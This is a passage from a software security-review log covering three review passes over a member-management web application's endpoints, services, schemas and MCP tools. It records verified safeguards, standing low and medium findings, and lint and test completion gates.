`node_modules` installed at all, the same fresh-worktree quirk pass 4 and
pass 8 both documented.

---

## Pass 8 (2026-10-13, watchdog pickup)

**Watchdog pickup.** The dedicated `/loop 30m /security-review` session had no
open security-review PR or branch (`search_pull_requests
head:claude/security-review-` returned nothing, and `git branch -r` showed no
stray branch). PR #3142 (Feature 06, Elections & ballots, pass 8) had merged
at 2026-10-13T01:40:06Z and its own body named Feature 07 as next, matching
`PROGRESS.md`'s Open PR note.

**Scope:** full diff since pass 7's merge commit `cc55dff6` (PR #2952) across
the four principal files plus their services, models and schemas, and this
feature's MCP surface — the same twelve files pass 6/7 declared:
`endpoints/users.py`, `endpoints/organizations.py`,
`endpoints/member_status.py`, `endpoints/member_leaves.py`,
`services/user_service.py`, `services/organization_service.py`,
`services/member_leave_service.py`, `models/user.py`, `schemas/user.py`,
`schemas/organization.py`, `app/mcp/tools/members.py`,
`app/mcp/tools/organization.py`. **Baseline:** `cc55dff6`. **Head:**
`8f1855a3`. 629 commits landed in the window; 14 of them touch a declared
file directly (`git log --oneline cc55dff6..origin/main -- <declared files>`).

**Not a zero-delta pass.** Real feature work landed in all twelve files
(1,060 insertions / 320 deletions across the twelve, per `git diff --stat`):
a narrower member directory endpoint and the owner-accepted `GET /users`
narrowing from pass 7 shipping in full, a lockout-unlock admin action, an
"undo a mistaken drop" window, phone-number validation consolidated onto one
new-writes-only helper, malware scanning added to the member-photo and
organization-logo upload paths, a guard against stripping the baseline
`member` position from an active account, and a near-total `Column(...)` →
`Mapped[...]/mapped_column(...)` mypy conversion across every model in
`models/user.py` (matching SEC-00 pass 8's codebase-wide finding about this
same migration, read here to confirm it changed annotations only). Every
hunk of every file's diff read in full against the checklist, not sampled.

**Read directly though outside the four principal files, because it extends
the `User` model or the MCP surface this feature owns:**
`app/mcp/registry.py` (a cross-cutting, already-landed change — not part of
this pass's own diff window by authorship, but load-bearing for the two MCP
files that are declared scope) and the new `member_badges.py` /
`member_badge_service.py` (badge-code issuance, outside the four declared
files, spot-checked because it adds a column and a unique index to `User`).

### Verified good ✅ (new this pass)

- **`GET /users/directory` (USR-8's narrowing, now reviewed end to end) is
  correctly org- and visibility-scoped.** `list_member_directory`
  (`users.py:198`) gates on the same `users.view`/`members.view`/
  `members.manage` OR-set as `GET /users` and delegates to
  `UserService.get_directory_for_organization` (`user_service.py:77`), which
  filters `organization_id == str(organization_id)` (the caller's own, never
  client-supplied), excludes soft-deleted and archived rows, and reuses the
  same `_visible_contact_fields` helper `get_users_for_organization` uses —
  so the directory and the management roster cannot disagree about which
  contact fields a given visibility setting shows. `MemberDirectoryEntry`
  (`schemas/user.py:547`) carries no `username`, `hire_date`, `station`,
  `platoon`, `membership_type` or classification field — confirmed by
  reading the schema, not the docstring's claim.
- **`POST /users/{user_id}/unlock` (new, `users.py:2439`) is sound.**
  `members.manage`-gated, rate-limited via the same `_rate_limit_admin_reset`
  dependency the reset-password/reset-mfa routes share, loads the target
  `User` row with `.with_for_update()` **and** an explicit
  `organization_id == current_user.organization_id` filter (XC-3), runs
  `_enforce_account_reset_ceiling` before mutating, refuses a 400 when the
  account is not actually locked (checked against a tz-aware "now", not a
  naive comparison that could mis-read a naive-stored timestamp), and clears
  both `locked_until` and `failed_login_attempts` together so the member
  gets the full attempt allowance back rather than landing re-locked on the
  next bad attempt. Audits `target_user_id`/`target_username`/
  `locked_until` — `target_username` matches the existing convention every
  other admin-action audit event in this file already uses (see below).
- **`GET`/`POST /users/{user_id}/undo-drop` (new, "undo a mistaken drop",
  `member_status.py`) are sound.** Both `members.manage`-gated; `_load_member`
  (`:145`) filters `organization_id` and `deleted_at.is_(None)` on every
  call, and the mutating path adds
  `.with_for_update().execution_options(populate_existing=True)` — two
  officers racing to undo the same drop cannot both reopen a service stint
  (Pitfall #27). `UNDO_DROP_RESTORE_STATUSES` deliberately excludes
  `suspended` — undoing a drop must not be usable to launder an unresolved
  suspension into an ordinary status — and the one-week window
  (`UNDO_DROP_WINDOW_DAYS`) is computed server-side from the row's own
  `status_changed_at`, never from client input. `MemberServiceHistoryService
.undo_separation` is a no-commit, no-exception helper that degrades to
  "nothing to reopen" rather than raising, so a hand-entered history record
  with no stint to reopen cannot 500 the endpoint.
- **`change_member_status`'s new lock ordering closes a last-administrator
  race this pass's own diff introduces the lock for.** When the target
  status is anything but `ACTIVE`, `lock_administrator_continuity` is now
  taken (`member_status.py:319-321`) **before** the target `User` row's own
  `.with_for_update()` lock, matching the file's own documented invariant
  that every path lock in the same order (the member-row-then-org-row
  ordering USR-10/pass-5 established for the membership-tier race is a
  different pair of locks and does not conflict with this one, since
  `change_member_status` never holds both the continuity lock and a
  _different_ member's row lock at once). `assert_not_last_administrator` —
  called only after both locks are held — now sees a consistent count rather
  than a snapshot that predates a concurrent demotion.
- **Malware scanning closed a gap on two image-upload paths in this
  feature's scope.** `users.py`'s `upload_photo` (`:2660-2672`) now calls
  `reject_if_malicious` on the decoded bytes before Pillow re-encodes them,
  and `organizations.py`'s `update_organization_profile` logo path
  (`:1562-1565`) now routes through `scan_and_validate_logo`, which decodes
  the base64 payload and calls the same `reject_if_malicious` before
  `validate_logo_image` runs — both now match the repo-wide pattern already
  in place at ten other upload sites (confirmed by reading
  `app/services/upload_scanning.py`'s `reject_if_malicious`/
  `scan_and_validate_logo` directly, not inferring from the call site).
- **`_refuse_base_position_removal` (W11-9, `users.py:1128-1148`) is applied
  on both role-mutation paths that can remove it** — the full-set replace
  (`assign_user_roles`) and the single-role removal
  (`remove_role_from_user`) — and is a 400 refusal, not a silent no-op, with
  an explicit archived-member exemption (an archived account's roles may
  still be edited). This is an availability/correctness guard, not a
  privilege-escalation path: it can only make a role grant _harder_ to
  remove, never easier to add.
- **`_validated_phone_changes` (W04-7, `users.py:133-150`) is applied
  identically on both mutation paths that accept a phone/mobile value**
  (`update_contact_info`, `update_user_profile`), each raising a 400 naming
  the field before anything else in the request is applied — so a rejected
  number does not leave the rest of the save half-applied. Read
  `validate_member_phone` (`app/utils/phone_numbers.py`) directly: blank
  clears to `None` (Pitfall #1's clearing semantics, not `??`), a value equal
  to what is already stored passes unchanged (grandfathers a number that
  predates the rule), and only a genuinely new value is validated against
  the 7–15-digit/extension pattern. No SQL or template built from this value
  — it is a stored field only.
- **Lock-state disclosure is now minimized, not merely present
  (W02-4, `users.py:874-889`).** `_redact_contact_fields` clears
  `locked_until` to `None` for every viewer who is not `members.manage`
  (the only role that can act on a lock), and clears it for an admin viewer
  too once the lock has actually expired — "a lock still in force is news;
  an expired timestamp is history," per the code's own comment. Checklist
  §5 ("list responses do not over-serialize") is satisfied here by
  construction rather than by a reviewer's judgment call.
- **`AdminUserCreate.status` cannot be used to create a member in a status
  that should only be reached through the status-change machinery
  (W08-1, `schemas/user.py:350-376`).** `_creatable_status` validates against
  a closed `CREATABLE_MEMBER_STATUSES = {"active", "inactive", "leave"}`
  allowlist — `dropped_voluntary`/`dropped_involuntary`/`retired`/
  `suspended`/`archived` are all rejected with a 400 naming the allowed set,
  so a create cannot bypass the property-return report, service-history
  stint-closing, or audit trail that `PATCH /{user_id}/status` triggers for
  those transitions. `users.py`'s own `create_member` then applies
  `UserStatus(user_data.status) if user_data.status else UserStatus.ACTIVE`
  — the validator, not the endpoint, is what makes this safe, confirmed by
  reading both together rather than trusting the field's description text.
- **The new `badge_code` column and its feature (`member_badges.py`,
  `member_badge_service.py`) are sound, spot-checked though outside this
  feature's four declared files.** Every query in `MemberBadgeService` filters
  `organization_id` directly on `User` (no parent-resolution needed — `User`
  carries the column). `get_member_badge` returns 404 (not 403) for a
  colleague's badge when the caller is neither the subject nor a badge
  officer, so the response does not confirm the member exists under that id.
  `resolve_badge` is rate-limited (120/min) and the legacy-short-id fallback
  only matches when exactly one row matches (`len(users) == 1`), refusing to
  guess between two collisions. The migration
  (`20261005_1810_ad3b979746f1_add_users_badge_code.py`) is idempotent and
  tolerates a `create_all`-only table (checklist §7's "a migration must
  tolerate a table only `create_all` builds" — guards on `_has_column("users",
"id")` first), and the new unique index is `(organization_id, badge_code)`,
  not global — a collision across organizations is not even possible, let
  alone exploitable. `badge_code` is confirmed absent from every response
  schema in `schemas/user.py` (grepped the file directly), matching the
  model's own doc comment that it must never reach a general user response.
- **The MCP permission gap this rotation's own checklist exists to catch is
  now closed for every MCP tool, including this feature's five.**
  `app/mcp/registry.py`'s `permissions` parameter is now a required,
  no-default keyword argument (confirmed by reading the function signature,
  not the docstring), so a tool cannot be registered without a decision, and
  `McpPrincipal.member_allows` (`app/mcp/principal.py:80-93`) fails closed
  for an OAuth-connected member — an empty permission tuple or an
  unresolved `member_permissions` refuses the call — while a service key is
  exempt by design (documented, and not this feature's trust boundary to
  second-guess). This feature's five tools (`list_members`, `get_member`,
  `get_department_profile`, `list_locations`, `get_location_description`)
  each now carry a `permissions=` tuple matching the equivalent REST
  endpoint's own gate (e.g. `list_members` → `("users.view", "members.view",
"members.manage")`, the same OR-set as `GET /users`). This change's own
  authorship is outside this pass's diff window (an unrelated mypy-fix
  commit, `c1b56a4b`), but it is load-bearing for two declared files, so it
  is read and confirmed here rather than assumed from its commit message.
- **All 77 routes across the four principal files enumerated mechanically,
  not sampled** (32 in `users.py`, 24 in `organizations.py`, 14 in
  `member_status.py`, 7 in `member_leaves.py`) — every one carries either a
  `require_permission`/`require_all_permissions` dependency or a bare
  `get_current_user` (self-or-admin-gated in the handler body for every
  by-id route in that category, re-confirmed unchanged for the five sites
  pass 4 named). `organizations.py` still carries no by-id path parameter
  except the pre-existing, allowlist-validated
  `/retention-policy/{record_class}`.
- **`member_name`/`target_username` in `log_audit_event`'s `event_data`
  on the two new endpoints (`admin_unlock_account`, `undo_member_drop`) is
  consistent with every other status-changing audit call in this file**
  (`change_member_status`, `archive_member`, `change_membership_type`,
  `set_compliance_exemption` all already carry `member_name` — grepped and
  compared directly), not a new PII-in-audit-log pattern. Naming the subject
  of an administrative action on their own record is the audit trail's own
  purpose; this is unchanged review territory, not re-litigated here.
- **No new `.ilike()`/`.like()` without `escape=`, raw `csv.writer`, or
  `window.confirm`/`alert`/`prompt`** in any of the twelve backend files or
  the frontend consumers of the new endpoints (`UndoDropControl.tsx`,
  `undoDropService.ts`, `memberDirectoryService.ts`, `memberBadgeService.ts`
  — grepped fresh this pass, 0 hits; `UndoDropControl.tsx` uses `useConfirm()`
  and `reason.trim() || undefined`, matching Pitfalls #16 and #1).
- **`Session`'s dead `previous_refresh_token`/`previous_refresh_expires_at`
  columns are fully gone, not merely unused** — confirmed 0 remaining
  references anywhere in `backend/app/`, and the removal is accompanied by
  its own migration
  (`20261004_2240_3b66b78c770b_drop_dead_refresh_rotation_grace_columns.py`).
  Outside this feature's declared scope (Auth/session lifecycle), read only
  because the column lived in `models/user.py`.

### Re-verified, not re-derived — all three standing findings unchanged

- **USR-5** (LOW/MED, unbounded lists; narrowed by the owner in pass 7) —
  `get_archived_members` now `member_status.py:946` (was `:771`),
  `list_users_with_roles` now `users.py:892` (was `:824`),
  `MemberLeaveService.list_leaves` still `member_leave_service.py:160`. All
  three unchanged in shape; line movement is this window's own insertions
  landing above them, not a regression. `leave_widget_summary`'s SQL-
  aggregate fix (already recorded `✅ Fixed` in `KNOWN_LIMITATIONS.md`) is
  unchanged this pass.
- **USR-8** (MED, `GET /users` sends the full roster record to every
  `members.view` holder; narrowed by the owner in pass 7) —
  `UserService.get_users_for_organization` still `user_service.py:22`,
  `UserListResponse` still `schemas/user.py` (grown but unchanged in shape),
  `list_users` still `users.py:123`. Still accepted unchanged by the owner's
  own pass-7 decision; the new `/directory` split is the owner's chosen
  remedy and is verified above, not re-litigated.
- **USR-10a** (LOW, `_tier_member_counts` not a locking read against
  `MembershipTierService.advance_all`) — `_tier_member_counts` now
  `member_status.py:1226` (was `:1051`), `update_membership_tier_config`
  now `:1263` (was `:1088`), its occupancy-check call site now `:1380`.
  `membership_tier_service.py`'s only change in this window is a
  type-annotation (mypy) fix to `current_stint_start` — confirmed by reading
  the diff — no locking or behavioral change, so the disposition and
  reasoning from pass 5 are unchanged. `docs/KNOWN_LIMITATIONS.md`'s three
  matching entries re-read and confirmed still accurate (they cite
  functions/files, not line numbers, so no edit is needed).

**0 application-code defects found, 0 fixes needed, 0 new findings.** Every
new surface this pass's real feature work introduced — a narrower directory
endpoint, an account-unlock action, an undo-drop window, consolidated phone
validation, upload malware scanning, a baseline-role-removal guard, and a
repo-wide MCP permission gate — was reviewed against the checklist and found
already correctly guarded by its own authors.

## Completion gate (pass 8)

| Check                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            | Result                                                       |
| ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------ |
| `flake8 app/ tests/ alembic/` (7.3.0, CI's pin)                                                                                                                                                                                                                                                                                                                                                                                                                                                                  | ✅ 0 violations                                              |
| `black --check app/ tests/ alembic/`                                                                                                                                                                                                                                                                                                                                                                                                                                                                             | ✅ clean (2202 files unchanged)                              |
| `isort --check-only app/ tests/ alembic/` — run against both the repo's declared 9.0.2 and CI's separately-pinned 9.0.1 (`.github/workflows/ci.yml` installs it explicitly in the lint job)                                                                                                                                                                                                                                                                                                                      | ✅ clean under both versions                                 |
| `python3 scripts/validate_migrations.py --strict`                                                                                                                                                                                                                                                                                                                                                                                                                                                                | ✅ 576 revisions, single head `5372d41aaf3e`                 |
| `python3 scripts/check_route_permissions.py --strict` (repo root)                                                                                                                                                                                                                                                                                                                                                                                                                                                | ✅ 267 routes, 0 errors, 0 warnings                          |
| `pytest tests/ -q -k "member_status or member_leave or property_return or user_list or platoon or users or organization or rank_grant or role_edit or audit_history or ceiling or administrative or membership_tier or capacity_locking or navigation_layout or setup_checklist or mcp or preferred_name or display_name or membership_number or membership_id or bottom_nav or email_choices or email_link_domain or service_period or rejoin or badge or undo_drop or directory or unlock or dashboard_pulse"` | ✅ 1,509 passed, 1 pre-existing skip (`py_vapid`), 0 failed  |
| `pytest tests/ -m "not integration and not slow and not docker"` (full unit suite — run broadly since this window touched the cross-cutting MCP permission gate and the `User`/`Organization` models' own mypy conversion)                                                                                                                                                                                                                                                                                       | ✅ 14,328 passed, 1 pre-existing skip (`py_vapid`), 0 failed |
| `cd frontend && npm run typecheck`                                                                                                                                                                                                                                                                                                                                                                                                                                                                               | ✅ 0 errors                                                  |
| `cd frontend && npm run lint`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    | ✅ 0 errors, 0 warnings                                      |
| Scoped frontend suite (`UndoDropControl`, `Members`, `MemberAdminEditPage`, `AddMember`, `UserSettingsPage`, `MemberProfilePage` — 5 files)                                                                                                                                                                                                                                                                                                                                                                      | ✅ 145 passed                                                |

`npm ci` was run at the worktree root first — this worktree had no
`node_modules` installed at all (not merely stale), consistent with pass 4's
documented quirk about a fresh worktree needing it before the first
`npm run lint`/`typecheck` attempt.

---

## Pass 7 (2026-10-05)

**Scope:** full domain since pass 6's merge (PR #2602, head `5ee64545d`):
`endpoints/users.py`, `endpoints/organizations.py`, `endpoints/member_status.py`,
`endpoints/member_leaves.py`, `services/user_service.py`,
`services/organization_service.py`, `services/member_leave_service.py`,
`models/user.py`, `schemas/user.py`, `schemas/organization.py`, and this
feature's own MCP surface (`app/mcp/tools/members.py`,
`app/mcp/tools/organization.py`).

**Not a zero-delta pass.** Three weeks of real feature work landed since pass
6 (2026-09-15): `git diff 5ee64545d..origin/main --stat` across the ten
declared files shows 1,259 insertions / 215 deletions across all ten (none
byte-identical this time), from ~29 non-merge commits — preferred names,
per-kind optional email choices, the phone bottom-navigation preference, an
IT-administrator-configurable email link domain, pattern-based membership-ID
generation (prefix/sequence/year tokens, fiscal-year support), length-of-
service tracking across a break in membership (`member_service_periods`),
logo upload validation on the organization profile, and several correctness
fixes (deactivated-row uniqueness collisions, profile-write redaction parity
with the read, a role-grant-ceiling false positive on a full role-set
replace). Every file's diff read in full against the checklist; `members.py`
(MCP) also diffed (`organization.py` MCP tool unchanged — 0 lines).

**Verified good ✅ (new this pass):**

- **Email link domain is correctly isolated from the generic settings path.**
  `OrganizationService.update_organization_settings` now strips the
  `email_link_domain` key from any incoming `settings_update` dict before the
  deep merge (`organization_service.py:429-436`, SEC-labelled in its own
  comment), so a `settings.manage` holder — not just the far narrower
  `system.manage_link_domain` grant the dedicated `PUT
/organization/settings/email/link-domain` route requires — cannot plant
  that key through any of the eight other call sites that reach the same
  service method and skip both the extra permission and the allowed-host
  check the dedicated route enforces. The filter is in the service layer, the
  one place all nine call sites converge, rather than duplicated per-route.
  Independently, `email_link_domain_service._writable_primary` fails closed
  (`PermissionError`) unless the caller's own org is the single "primary"
  organization the deployment serves, and `set_link_domain`/`clear_link_domain`
  both route the submitted URL through `settings.validate_link_domain` (host
  must be in `TRUSTED_HOSTS`/`ALLOWED_ORIGINS`) before it is stored or
  applied — two independent backstops behind the permission gate. Confirmed
  `system.manage_link_domain` (`core/permissions.py:489-496`) is granted to no
  default position, matched only by the wildcard wildcard `*` (System
  Owner/`it_manager`), by reading `DEFAULT_POSITIONS` directly rather than
  trusting the comment.
- **`assign_user_roles`'s narrowed escalation check does not open a grant
  path.** The ceiling check (`_enforce_role_grant_ceiling`) now excludes role
  ids the target already holds (`held = {str(r.id) for r in user.roles}`,
  read via the same `selectinload(User.roles)` at the top of the handler,
  before any mutation) from the set checked against the caller's own
  permissions, fixing a false-positive (and false CRITICAL escalation report)
  on a full-set replace that keeps an existing over-privileged role. Verified
  this cannot be used to _add_ an unentitled grant: a role id still has to be
  in `role_assignment.role_ids` to reach `roles` at all, and the only ids
  excluded from the ceiling check are ones the target's own current row
  already carries — so the set actually being checked is exactly "ids being
  newly added", matching the code comment's own reasoning. `add_role_to_user`
  (single-role add, not a full-set replace) was not touched and still checks
  every role passed to it.
- **Profile-write redaction now matches the read.** `_profile_response` (both
  `update_contact_info` and `update_user_profile`) now redacts the returned
  payload through the same `_redact_profile_for_viewer` helper
  `get_user_with_roles` (the read) uses, for the identical reason that
  function's own docstring states: before this pass, a `users.edit` holder
  without `members.manage` who edited a colleague's own profile got back the
  full unredacted row from the write response — date of birth, emergency
  contacts, home address — even though the read redacts exactly those fields
  for the same viewer. Read the diff in full rather than trusting the
  docstring's own framing; the two exemptions (subject, `members.manage`) are
  identical on both paths, confirmed by direct comparison of
  `_redact_profile_for_viewer` against `get_user_with_roles`'s inlined
  pre-pass-7 logic (now replaced by the same call).
- **New `member_service_periods` table and its one FK are sound.**
  `created_by` is `ondelete="SET NULL"` and correctly `nullable=True`
  (CLAUDE.md Pitfall #2); `organization_id`/`user_id` are `ondelete="CASCADE"`,
  both `nullable=False` (no Pitfall #2 concern — CASCADE needs no nullable
  column). `change_member_status` now locks the target `User` row
  (`.with_for_update()` + `populate_existing=True`) before reading
  `previous_status` and deciding whether to open/close a service stint — a
  genuine new Pitfall #27 guard: two officers dropping the same member at
  once previously raced to both read "active" and both record a separation,
  double-crediting the break. `MemberServiceHistoryService` itself is outside
  this feature's declared scope (not independently re-audited this pass).
- **Membership-ID pattern generation stays within existing invariants.** The
  new `MembershipIdSettings.pattern`/`padding`/`start_number`/`reset_yearly`/
  `year_basis`/`fiscal_year_label` fields are all bounded (`max_length`,
  `ge`/`le`) and the `_pattern_is_usable` model validator (`schemas/
organization.py`) rejects a pattern whose longest producible number exceeds
  `MAX_MEMBERSHIP_NUMBER_LENGTH` — closing the same "unbounded stored
  string reaching a fixed-width column" shape Pitfall-adjacent checks exist
  for elsewhere, before it can reach `User.membership_number`. The counter
  (`counter_year`) is deliberately excluded from the schema (kept in the
  stored JSON, not client-writable) so a settings-screen save cannot roll it
  back. `generate_next_membership_id` still locks the `Organization` row
  `with_for_update()` before reading the counter (unchanged from pass 4);
  the new `_first_free_membership_id` scan (shared with the read-only
  preview) runs inside that same lock in the generator path, and
  `_membership_number_ever_held` checks both `membership_number` and
  `previous_membership_number` so a generated id can never collide with a
  number a former member is owed back.
- **Typed-in membership numbers now also check the reservation, not just
  current use.** `ensure_membership_number_available` (used by both
  `create_member` and `update_user_profile`'s manual-entry path) checks
  `membership_number_in_use` (any current row — correctly _not_
  `deleted_at`-filtered, since the unique index isn't either, matching this
  pass's own `create_member`/`update_contact_info` fix for the same
  deactivated-row collision shape) and `membership_number_reserved` (a former
  member's number, held for their return) before accepting a typed-in value.
  Both are plain counts scoped by `organization_id` — no cross-tenant
  surface.
- **The MCP roster tool's new `preferred_name` field and search clause stay
  within this tool's existing, narrower-than-`GET /users` shape.**
  `members.py`'s `_member()` now reports `full_name` (relabelled to the legal
  name explicitly, via the new `format_legal_name` helper — previously this
  field _was_ the display name under a different name, a latent naming
  mismatch with the REST API's `full_name`, not a security issue since
  nothing consumed it as an identifier), `display_name`, and `preferred_name`
  — still no contact/PII fields, matching USR-8's own reasoning for why this
  tool was left narrower than `GET /users` back in pass 6. The roster search
  clause's new `User.preferred_name.ilike(pattern, escape=LIKE_ESCAPE_CHAR)`
  arm uses the same escaped `like_pattern()` as the pre-existing
  first/last-name arms.
- **No new `.ilike()`/`.like()` without `escape=`, raw `csv.writer`, or
  `window.confirm`/`alert`/`prompt`** in any of the ten backend files
  (grepped fresh this pass — 0 hits). `BottomNavigationPreference`'s stored
  paths are validated by a bounded regex (`^/[a-z0-9][a-z0-9/-]{0,63}$`,
  `max_length` 64 implicitly) but are compared against a frontend-owned tab
  list and never rendered or used in a redirect — no injection or open-
  redirect surface even though the value round-trips through a JSON column.
- **`/users/me/email-choices`, `/users/me/bottom-navigation`, and
  `/users/welcome-email-available`** are all new GET/PUT routes under
  `/users`, which `frontend/src/utils/apiCache.ts`'s `UNCACHEABLE_PREFIXES`
  already covers with a prefix-only (no trailing slash) `/users` entry — no
  new entry needed. None return PII beyond what the existing roster/profile
  endpoints already do (email-choices reports the caller's own notification
  preferences; the other two are booleans/path lists).
- **Re-verified, not re-derived — all three open findings unchanged, current
  line numbers updated** (file growth, not regressions): **USR-5** (unbounded
  lists) — `get_archived_members` now `member_status.py:771` (was 751),
  `list_users_with_roles` now `users.py:824` (was 700), `leave_widget_summary`
  still `member_leaves.py:53`, `MemberLeaveService.list_leaves` still
  `member_leave_service.py:160`. **USR-8** (over-broad `GET /users` field
  set) — `UserService.get_users_for_organization` still `user_service.py:24`,
  `UserListResponse` now `schemas/user.py:462` (was 349 — the file grew
  `preferred_name`/`display_name` fields above this class), `list_users`
  still `users.py:102`-area (now `121`, same shift). **USR-10a**
  (`_tier_member_counts` not a locking read) — `member_status.py:1051`
  (helper, was 1031) and `:1088` (`update_membership_tier_config`, was
  1068), both outside this pass's diff region (the membership-tier config
  endpoints were not touched since pass 6). `docs/KNOWN_LIMITATIONS.md`'s
  three matching entries updated with the current line numbers (no content
  change — all three still accurate).

**0 application-code defects found, 0 fixes needed, 0 new findings.** Every
new surface this pass's real feature work introduced was reviewed against
the checklist and found already correctly guarded by the feature's own
authors — including one finding (the `email_link_domain` settings-path
isolation) that is itself a security hardening landed in this window, now
independently re-verified rather than taken on its commit message's word.

## Completion gate (pass 7)

| Check                                                                                                                                                                                                                                                                                                                                                                                                                                         | Result                                                       |
| --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------ |
| `flake8 app/ tests/ alembic/`                                                                                                                                                                                                                                                                                                                                                                                                                 | ✅ 0 violations                                              |
| `black --check app/ tests/ alembic/`                                                                                                                                                                                                                                                                                                                                                                                                          | ✅ clean (1876 files unchanged)                              |
| `isort --check-only app/ tests/ alembic/`                                                                                                                                                                                                                                                                                                                                                                                                     | ✅ clean                                                     |
| `validate_migrations.py --strict`                                                                                                                                                                                                                                                                                                                                                                                                             | ✅ 512 revisions, single head `34d3d56d1479`                 |
| `check_route_permissions.py --strict`                                                                                                                                                                                                                                                                                                                                                                                                         | ✅ 244 routes, 0 errors, 0 warnings                          |
| `pytest tests/ -k "member_status or member_leave or property_return or user_list or platoon or users or organization or rank_grant or role_edit or audit_history or ceiling or administrative or membership_tier or capacity_locking or navigation_layout or setup_checklist or mcp or preferred_name or display_name or membership_number or membership_id or bottom_nav or email_choices or email_link_domain or service_period or rejoin"` | ✅ 1,179 passed, 1 pre-existing skip (`py_vapid`), 0 failed  |
| `pytest tests/ -m "not integration and not slow and not docker"` (full unit suite — run broadly since this pass touched the shared `email_policy`/`NotificationPreferences` surface and the MCP roster tool)                                                                                                                                                                                                                                  | ✅ 12,625 passed, 1 pre-existing skip (`py_vapid`), 0 failed |
| `cd frontend && npm run typecheck`                                                                                                                                                                                                                                                                                                                                                                                                            | ✅ 0 errors                                                  |
| `cd frontend && npm run lint`                                                                                                                                                                                                                                                                                                                                                                                                                 | ✅ 0 errors, 0 warnings                                      |
| Scoped frontend suite (`Members`, `MemberAdminEditPage`, `AddMember`, `UserSettingsPage`, `MemberProfilePage`, `BottomNavigationSettings`, `BottomNavigation`, `AppLayout.navigationLayout`, `memberName` — 9 files)                                                                                                                                                                                                                          | ✅ 191 passed                                                |

---

## Pass 6 (2026-09-15)

**Scope:** full domain since pass 5's merge commit `d245a9e21` (PR #2553):
`endpoints/users.py`, `endpoints/organizations.py`, `endpoints/member_status.py`,
`endpoints/member_leaves.py`, `services/user_service.py`,
`services/organization_service.py`, `services/member_leave_service.py`,
`models/user.py`, `schemas/user.py`, `schemas/organization.py`.

**Near-zero delta since pass 5.** `git diff d245a9e21..origin/main --stat` across
all ten declared files: eight are **byte-identical** to pass 5's own reviewed
state (`users.py`, `member_leaves.py`, `services/user_service.py`,
`services/member_leave_service.py`, `models/user.py`, `schemas/user.py`,
`schemas/organization.py`, `organizations.py`), despite unrelated commits
landing on `main` since pass 5's merge. Two files changed, both from unrelated
feature work, both read in full and independently re-verified sound:

- **`member_status.py` (+25/-4, commit `9451d44bd`)** — `change_membership_type`'s
  tier-id gate previously rejected the legacy `LEGACY_MEMBERSHIP_TYPES` vocabulary
  (e.g. `"administrative"`) whenever an org had at least one tier configured, which
  made the very next line's rank-clearing enforcement (an administrative member
  must drop any operational rank, since a rank's default permissions union into
  the member's effective set) dead code for every org running the tier ladder —
  the one value that satisfies `is_administrative` was the one value the gate
  rejected. Fixed by widening the accepted set to
  `set(valid_tier_ids) | LEGACY_MEMBERSHIP_TYPES`. Re-verified from this pass's
  own angle (tenancy and locking, not the eligibility question the commit
  itself was about): the row lock ordering, `populate_existing=True`, and the
  Organization-row lock USR-10 added are all still present and unchanged at
  their documented lines (`member_status.py:836-859`); the widened `accepted`
  set only changes which values pass validation, not what is locked or how —
  no new by-id query, no new client-supplied FK, no regression on USR-10's fix.
- **`organization_service.py` (+13/-0, commit `468d4feab`)** — `email_section =
normalize_stored_platform(email_section)` added inside
  `update_organization_settings`'s email-secret-handling block, to settle a
  legacy or absent platform label before the identity-change secret-clearing
  logic judges it. Re-verified: `email_section` at this point is a key inside
  `updated_settings`, itself the return value of `_deep_merge_settings(current_settings,
settings_update)` where `current_settings = copy.deepcopy(org.settings or
{})` (`organization_service.py:409`) — the mutation lands on a fresh
  deep-merged structure, never a reference into `org.settings` itself, so
  Pitfall #12 does not apply here (there is nothing shared with SQLAlchemy's
  committed state to mutate through). No new by-id query, no new secret
  exposure — `normalize_stored_platform` only rewrites a label, and the
  existing secret-redaction/identity-change logic three lines below it is
  unchanged.

**First review of this feature's own MCP surface**
(`app/mcp/tools/members.py`, `app/mcp/tools/organization.py`), per the
precedent Elections/Documents/Apparatus/Facilities established reviewing
their own MCP surfaces in recent passes:

- `members.py`'s `list_members`/`get_member` filter
  `User.organization_id == principal.organization_id` directly (no
  parent-resolution needed — `User` carries the column itself). The response
  projection (`_member()`) carries no contact/PII fields at all — no phone,
  email, address, DOB, username, or membership number — a narrower shape than
  even `GET /users`' `UserListResponse` (USR-8's open finding), and
  `compliance_exempt` is explicitly and deliberately omitted by a code
  comment matching this feature's own USR-8 reasoning about that field's
  sensitivity. Search goes through `like_pattern()` with
  `escape=LIKE_ESCAPE_CHAR` (Pitfall #25); both the listing and the count
  query are bounded via `clamp_limit`/`clamp_offset` and SQL-level
  `.offset()/.limit()`, not an in-memory slice (Checklist §6).
- `organization.py`'s `get_department_profile` returns only name, type,
  timezone, county, website, founded year, FDID, enabled modules and an
  active-location count — no settings secrets, no email/auth configuration,
  matching the redaction discipline `organizations.py`'s own `/settings`
  route already enforces for non-`settings.manage` callers. `list_locations`/
  `get_location_description` filter `Location.organization_id ==
principal.organization_id`, are bounded/paged the same way, and run
  free-text location descriptions through `scrub_text()` before they leave
  the tool.
- **Unlike `elections.py` before ELEC-06 pass 6**, `members.py`'s tools
  already had org-scoping, PII-exclusion, wildcard-escaping and pagination
  coverage in `tests/test_mcp_tools.py` (`TestRoster`, `TestEleventhRoundFindings`)
  before this pass — confirmed by reading the tests, not inferred from their
  names: `test_list_members_is_org_scoped`, `test_list_members_never_carries_contact_details`,
  and `test_roster_filters_and_pages_in_sql`'s `search="%"` case (asserts
  `total == 0`, proving the escape is live, not merely present in the call).
  `get_department_profile` also had coverage (`test_department_profile`,
  secret-field assertions).
- **Gap found, not a leak, in `organization.py`'s location tools
  specifically:** unlike every other listing tool audited under this
  rotation's own precedent, nothing exercised `list_locations`/
  `get_location_description`'s org-scoping — `test_locations_are_paged_and_bounded`
  covers pagination, chunking and text-scrubbing for a single org, but no
  test constructs a second org's principal. The code was already correct
  (`_active_locations()` filters `organization_id` directly, same shape as
  every other tool). Added `TestThirtySecondRoundFindings::test_locations_are_org_scoped`,
  confirmed to fail against deliberately reintroduced unscoped code (removed
  the `organization_id` clause from `_active_locations`, re-ran — got
  `assert 1 == 0` — then restored and re-ran clean) before counting it as a
